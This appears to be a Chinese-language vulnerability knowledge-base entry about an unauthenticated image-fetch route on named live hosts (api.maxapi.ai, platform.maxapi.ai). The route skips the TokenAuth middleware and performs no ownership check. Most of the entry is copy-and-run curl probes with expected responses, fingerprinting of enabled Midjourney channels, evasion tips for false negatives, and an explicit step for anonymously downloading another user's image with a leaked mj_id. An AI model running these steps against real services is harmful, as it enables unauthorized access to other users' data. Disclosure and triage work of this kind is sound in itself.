# api.maxapi.ai / platform.maxapi.ai GET /mj/image/:id 未挂 TokenAuth（CVE-2026-9306 第七实例族）

> 主条目：**kb#1293**（六实例族合并版，含源码判据与逐代际定级边界）。fork 对照口径另见 kb#28217。
> 本条为**第七实例族**，两点独有增量：
> ① 面更多：`api.maxapi.ai` / `platform.maxapi.ai` / `v2.maxapi.ai` 三面同源（v2 为 SPA 回落，非漏洞面）；
> ② **MJ 通道确已启用**（8 个 midjourney 模型 + `/api/status` 的 `MidjourneyEnabled:true`）⇒ 平台会产出真实 mj_id，
> 影响可落地，故定 **high**（此前多数实例因 `mj_* = 0` 只能定 low/medium）。

## 原理
gin 路由组内 `GET /image/:id` 注册在 `relayMjRouter.Use(middleware.TokenAuth(), middleware.Distribute())` **之前**，
请求完全不经过鉴权中间件；handler 用 `model.GetByOnlyMJId(taskId)` 仅按 `mj_id` 全局查任务、**无 user_id 归属校验**，
命中即服务端 `httpClient.Get(midjourneyTask.ImageUrl)` 并 `io.Copy` 透传 → 未认证跨用户读图 + 可被当作 server-side request validation 中继面。

## 前置条件
- 零凭据：无 Authorization / Cookie / 会话。
- 结构判定不需要 mj_id；**实际取图**需要一枚有效 mj_id（Discord snowflake，18–19 位纯数字串）。
  本实例 MJ 通道启用，平台日常产出 mj_id，任一 mj_id 泄露（前端/分享链接/日志）即可被匿名读取。
- 必须 `curl --noproxy '*'` 直连（走本机/平台代理会 502 或改写响应 = 最常见假阴性）。

## 复现（照抄可跑，串行间隔 ≥3s）
```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
# ① 主判据：未认证进入 handler（业务信封，不是 401）
curl -sS -k --noproxy '*' -m 15 -A "$UA" -D- \
  "https://api.maxapi.ai/mj/image/0741798445574458"
#   命中：HTTP/2 400 / 37B / content-type: application/json
#   {"error":"midjourney_task_not_found"}
#   判读：400=仅 mj_id 未命中，说明请求已越过 TokenAuth

# ② 排除「挂了 TokenAuth 但放行」
curl -sS -k --noproxy '*' -m 15 -A "$UA" \
  -H 'Authorization: Bearer sk-INVALIDPROBE131707' \
  -o /dev/null -w '%{http_code} %{size_download}\n' \
  "https://api.maxapi.ai/mj/image/0741798445574458"
#   命中：400 37（与 ① 逐字节同形）

# ③ 决定性差分：同 /mj 前缀同中间件组的兄弟路由必须 401
curl -sS -k --noproxy '*' -m 15 -A "$UA" \
  -H 'Authorization: Bearer sk-INVALIDPROBE131707' \
  "https://api.maxapi.ai/mj/task/1/fetch"
#   命中：HTTP/2 401 / 116B
#   {"error":{"message":"Invalid token. (request id: ...)","type":"shell_api_error"}}

# ④ 等价面 + mode 前缀变体
curl -sS -k --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' \
  "https://platform.maxapi.ai/mj/image/0741798445574458"        # 400 37
curl -sS -k --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' \
  "https://api.maxapi.ai/mj/mj/image/1"                          # 400 37

# ⑤ 影响落地判定：MJ 通道是否启用
curl -sS -k --noproxy '*' "https://api.maxapi.ai/api/pricing" | \
  python3 -c 'import sys,json;d=json.load(sys.stdin);n=[x["model_name"] for x in d["data"]];print(len(n),[m for m in n if "midjourney" in str(m)])'
curl -sS -k --noproxy '*' "https://api.maxapi.ai/api/status" | grep -o 'MidjourneyEnabled":[a-z]*'
#   命中：8 个 midjourney 模型；"MidjourneyEnabled":true

# ⑥ 命中有效 mj_id 时的利用形态（需先拿到 snowflake）
curl -sS -k --noproxy '*' -o out.png -D- "https://api.maxapi.ai/mj/image/<有效mj_id>"
#   预期：200 + image/*（服务端抓 ImageUrl 后 io.Copy 透传）
```

## 判据表
| 现象 | 结论 |
|---|---|
| 400 / 37B `{"error":"midjourney_task_not_found"}`（无凭据与伪造 Bearer 同形） | 未认证可达，结构性缺陷成立 |
| 同组 `/mj/task/:id/fetch` 同头 401 | 鉴权边界恰在 `/mj/image/:id` 之后（注册顺序缺陷） |
| `/api/pricing` 有 midjourney 模型 / `MidjourneyEnabled:true` | MJ 通道启用 → 影响可落地，定 high |
| `/api/pricing` 无 mj_* 或 401 | 无可用 mj_id → 据实定 low（结构成立、数据面未落地） |
| `/mj/image/:id` 回 401 | 已修复，本条不成立 |
| 200 + 大段 text/html | SPA 回落（如 v2.maxapi.ai），该主机不是漏洞面 |

## 失败常见原因
1. 走代理 → 502 / 响应被改写 / TLS EOF；必须 `--noproxy '*'`。
2. 用整数任务 id 判定 → 整数 id 走带归属校验的 `GetByMJId(userId, mjId)`，语义不同；必须用 snowflake 形态字符串。
3. 只打 `v2.maxapi.ai` → 该主机 `/mj/*` 由 SPA 路由接管（200/3402B text/html），误判「已修」。
4. 目标已升级修复 → ① 变 401，与 ③ 同形，直接判死。